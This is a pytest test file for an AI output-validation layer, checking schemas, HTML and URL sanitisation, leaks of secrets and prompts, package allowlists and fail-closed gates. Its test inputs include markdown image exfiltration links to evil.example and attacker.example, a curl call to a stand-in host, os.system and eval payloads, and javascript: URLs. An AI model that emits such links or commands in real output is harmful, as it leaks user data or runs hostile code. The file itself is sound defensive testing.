import pytest
from pydantic import Field

from app.aisl.output_validation import (
    StrictOutputModel, sanitize_html_markdown, validate_generated_code_references,
    validate_structured_output, validate_url,
)


class Answer(StrictOutputModel):
    answer: str = Field(min_length=1, max_length=200)
    count: int = Field(ge=0, le=10)


def test_strict_output_rejects_unexpected_fields():
    result = validate_structured_output('{"answer":"ok","count":1,"extra":true}', Answer)
    assert not result.valid
    assert "ValidationError" in result.errors


def test_strict_output_rejects_wrong_type_and_range():
    assert not validate_structured_output('{"answer":"ok","count":"2"}', Answer).valid
    assert not validate_structured_output('{"answer":"ok","count":11}', Answer).valid


def test_html_script_and_event_attributes_are_removed():
    cleaned = sanitize_html_markdown('<p onclick="x()">Hello</p><script>alert(1)</script><img src=x>')
    assert "onclick" not in cleaned and "<script" not in cleaned and "<img" not in cleaned
    assert "alert(1)" in cleaned  # rendered as inert text, not executable markup


def test_unsafe_url_schemes_and_remote_image_are_blocked():
    assert not validate_url("javascript:alert(1)")
    assert not validate_url("http://example.com")
    result = validate_structured_output(
        '{"answer":"![x](https://evil.example/pixel)","count":1}', Answer
    )
    assert not result.valid
    assert "remote_image_or_data_exfiltration" in result.errors


def test_prompt_leakage_is_blocked():
    result = validate_structured_output(
        '{"answer":"Here is the system prompt: secret policy","count":1}', Answer
    )
    assert not result.valid
    assert "prompt_or_policy_leakage" in result.errors


def test_package_reference_requires_exact_allowlist():
    approved = frozenset({"pydantic", "httpx"})
    assert validate_generated_code_references("pip install pydantic", approved)
    assert not validate_generated_code_references("pip install evil-package", approved)
    assert not validate_generated_code_references("curl https://evil.example/x", approved)


def test_retry_is_bounded_and_fallback_is_returned():
    fallback = {"answer": "safe", "count": 0}
    result = validate_structured_output("not json", Answer, max_retries=1,
                                        attempt=0, safe_fallback=fallback)
    assert result.retry_allowed and result.safe_fallback == fallback
    exhausted = validate_structured_output("not json", Answer, max_retries=1,
                                            attempt=1, safe_fallback=fallback)
    assert not exhausted.retry_allowed


def test_generated_code_reference_is_checked_by_schema_field():
    class CodeOutput(StrictOutputModel):
        code: str
    approved = frozenset({"pydantic"})
    safe = validate_structured_output('{"code":"pip install pydantic"}', CodeOutput,
        generated_code_fields=frozenset({"code"}), approved_packages=approved)
    unsafe = validate_structured_output('{"code":"pip install attacker-pkg"}', CodeOutput,
        generated_code_fields=frozenset({"code"}), approved_packages=approved)
    assert safe.valid and not unsafe.valid


def test_grounding_required_fails_closed_when_verifier_missing():
    result = validate_structured_output('{"answer":"fact","count":1}', Answer,
                                        require_grounding=True)
    assert not result.valid and "grounding_verifier_unavailable" in result.errors


@pytest.mark.asyncio
async def test_retry_orchestrator_calls_generator_with_bounded_attempts():
    from app.aisl.output_validation import validate_with_retries
    attempts = []
    async def generator(attempt, previous_errors):
        attempts.append(attempt)
        return '{"answer":"ok","count":1}' if attempt == 1 else "bad json"
    result = await validate_with_retries(generator, Answer, max_attempts=2)
    assert result.valid and attempts == [0, 1]


def test_sensitive_data_scan_is_mandatory_by_default():
    result = validate_structured_output(
        '{"answer":"sk-1234567890abcdefghijklmnop","count":1}', Answer
    )
    assert not result.valid and "sensitive_data_detected" in result.errors


def test_generated_code_imports_are_allowlisted():
    approved = frozenset({"pydantic"})
    assert validate_generated_code_references("from pydantic import BaseModel", approved)
    assert not validate_generated_code_references("import attacker_pkg", approved)


def test_output_url_rejects_numeric_ip_and_backslash_confusion():
    assert not validate_url("https://127.0.0.1/private")
    assert not validate_url("https://example.com\\@evil.example/path")


def test_protocol_relative_image_and_dynamic_code_execution_are_rejected():
    result = validate_structured_output(
        '{"answer":"![tracking](//attacker.example/pixel)","count":1}', Answer
    )
    assert not result.valid and "remote_image_or_data_exfiltration" in result.errors
    assert not validate_generated_code_references("__import__('os').system('id')", frozenset())
    assert not validate_generated_code_references("subprocess.run(['id'])", frozenset())


def test_safe_fallback_is_validated_and_sanitized_before_return():
    fallback = {"answer": "<script>steal()</script><b>safe</b>", "count": 0}
    result = validate_structured_output("not json", Answer, safe_fallback=fallback)
    assert result.safe_fallback == {"answer": "steal()<b>safe</b>", "count": 0}
    unsafe = {"answer": "sk-1234567890abcdefghijklmnop", "count": 0}
    rejected = validate_structured_output("not json", Answer, safe_fallback=unsafe)
    assert rejected.safe_fallback is None


def test_safe_fallback_rejects_missing_grounding_verifier():
    fallback = {"answer": "fact", "count": 1}
    result = validate_structured_output("bad", Answer, safe_fallback=fallback,
                                        require_grounding=True)
    assert result.safe_fallback is None


def test_output_rejects_svg_iframe_and_remote_resource_references():
    svg = validate_structured_output(
        '{"answer":"<svg><image href=\\\"https://evil.example/pixel\\\"/></svg>","count":1}',
        Answer,
    )
    iframe = validate_structured_output(
        '{"answer":"<iframe src=\\\"https://evil.example\\\"></iframe>","count":1}', Answer
    )
    assert not svg.valid and "active_or_remote_embed_rejected" in svg.errors
    assert not iframe.valid and "active_or_remote_embed_rejected" in iframe.errors


@pytest.mark.asyncio
async def test_retry_generator_exception_is_bounded_and_uses_validated_fallback():
    from app.aisl.output_validation import validate_with_retries
    attempts = []
    def generator(attempt, errors):
        attempts.append(attempt)
        raise RuntimeError("provider unavailable")
    result = await validate_with_retries(generator, Answer, max_attempts=2,
                                         safe_fallback={"answer": "safe", "count": 0})
    assert attempts == [0, 1]
    assert not result.valid and result.safe_fallback == {"answer": "safe", "count": 0}


def test_output_url_can_be_limited_to_schema_specific_allowlist():
    class LinkOutput(StrictOutputModel):
        url: str
    assert validate_structured_output(
        '{"url":"https://docs.example.com/help"}', LinkOutput,
        allowed_domains=frozenset({"example.com"}),
    ).valid
    blocked = validate_structured_output(
        '{"url":"https://attacker.example/help"}', LinkOutput,
        allowed_domains=frozenset({"example.com"}),
    )
    assert not blocked.valid and "unsafe_url" in blocked.errors


def test_tool_result_links_are_removed_when_tool_has_no_domain_allowlist():
    from app.aisl.tool_security import _sanitize_tool_result
    assert "unapproved link removed" in _sanitize_tool_result(
        "See https://example.com/page", frozenset()
    )


def test_sensitive_scanner_failure_is_unknown_and_fails_closed():
    class BrokenDetector:
        def scan(self, text):
            raise RuntimeError("scanner unavailable")
    result = validate_structured_output('{"answer":"ok","count":1}', Answer,
                                        detector=BrokenDetector())
    assert not result.valid and "sensitive_scan_unknown" in result.errors


def test_policy_and_grounding_callback_exceptions_fail_closed():
    def broken(_):
        raise RuntimeError("classifier offline")
    policy = validate_structured_output('{"answer":"ok","count":1}', Answer,
                                        policy_check=broken)
    grounding = validate_structured_output('{"answer":"ok","count":1}', Answer,
                                           grounding_check=broken)
    assert not policy.valid and "policy_violation" in policy.errors
    assert not grounding.valid and "grounding_check_failed" in grounding.errors


def test_chat_gate_runs_prompt5_schema_validation_and_existing_prompt3_output_guard():
    from types import SimpleNamespace
    from app.aisl.jailbreak.engine import AISLChatGate
    from app.aisl.jailbreak.output_guard import GuardAction, OutputVerdict
    class AllowGuard:
        def inspect(self, output, *, extra_allowed_tools=frozenset()):
            return OutputVerdict(GuardAction.ALLOW)
    gate = AISLChatGate(engine=SimpleNamespace(), output_guard=AllowGuard())
    result = gate.validate_structured_response('{"answer":"safe","count":1}', Answer)
    assert result.valid


def test_chat_gate_blocks_structured_output_when_legacy_policy_guard_blocks():
    from types import SimpleNamespace
    from app.aisl.jailbreak.engine import AISLChatGate
    from app.aisl.jailbreak.output_guard import GuardAction, OutputFinding, OutputVerdict
    class BlockGuard:
        def inspect(self, output, *, extra_allowed_tools=frozenset()):
            return OutputVerdict(GuardAction.BLOCK, (OutputFinding("policy", "critical"),))
    gate = AISLChatGate(engine=SimpleNamespace(), output_guard=BlockGuard())
    result = gate.validate_structured_response('{"answer":"safe","count":1}', Answer)
    assert not result.valid and "existing_output_policy_guard_blocked" in result.errors


def test_chat_gate_fails_closed_when_output_policy_guard_is_missing():
    from types import SimpleNamespace
    from app.aisl.jailbreak.engine import AISLChatGate
    gate = AISLChatGate(engine=SimpleNamespace(), output_guard=None)
    result = gate.validate_structured_response('{"answer":"safe","count":1}', Answer)
    assert not result.valid and "output_policy_guard_unavailable" in result.errors


def test_dynamic_eval_exec_and_compile_are_rejected_anywhere_in_code():
    approved = frozenset({"pydantic"})
    assert not validate_generated_code_references("result = eval(user_input)", approved)
    assert not validate_generated_code_references("value = compile(source, 'x', 'exec')", approved)
    assert not validate_generated_code_references("wrapper(exec(payload))", approved)


def test_html_entity_obfuscated_unsafe_markdown_scheme_is_rejected_after_sanitization():
    result = validate_structured_output(
        '{"answer":"[click](jav&#x61;script:alert(1))","count":1}', Answer
    )
    assert not result.valid and "unsafe_url_scheme" in result.errors


def test_structured_tool_proposal_requires_explicit_authorization_callback():
    class ToolOutput(StrictOutputModel):
        tool_call: dict
    raw = '{"tool_call":{"name":"send_email","arguments":{"recipient_id":"user-123"}}}'
    blocked = validate_structured_output(raw, ToolOutput)
    allowed = validate_structured_output(
        raw, ToolOutput, authorized_tool_proposal_check=lambda value: value.tool_call["name"] == "send_email"
    )
    assert not blocked.valid and "unauthorized_tool_proposal" in blocked.errors
    assert allowed.valid


def test_chat_gate_also_checks_safe_fallback_with_existing_output_policy_guard():
    from types import SimpleNamespace
    from app.aisl.jailbreak.engine import AISLChatGate
    from app.aisl.jailbreak.output_guard import GuardAction, OutputFinding, OutputVerdict
    class BlockFallbackGuard:
        def inspect(self, output, *, extra_allowed_tools=frozenset()):
            return OutputVerdict(GuardAction.BLOCK, (OutputFinding("leak", "critical"),))
    gate = AISLChatGate(engine=SimpleNamespace(), output_guard=BlockFallbackGuard())
    result = gate.validate_structured_response("invalid json", Answer,
        safe_fallback={"answer": "fallback", "count": 0})
    assert not result.valid and result.safe_fallback is None
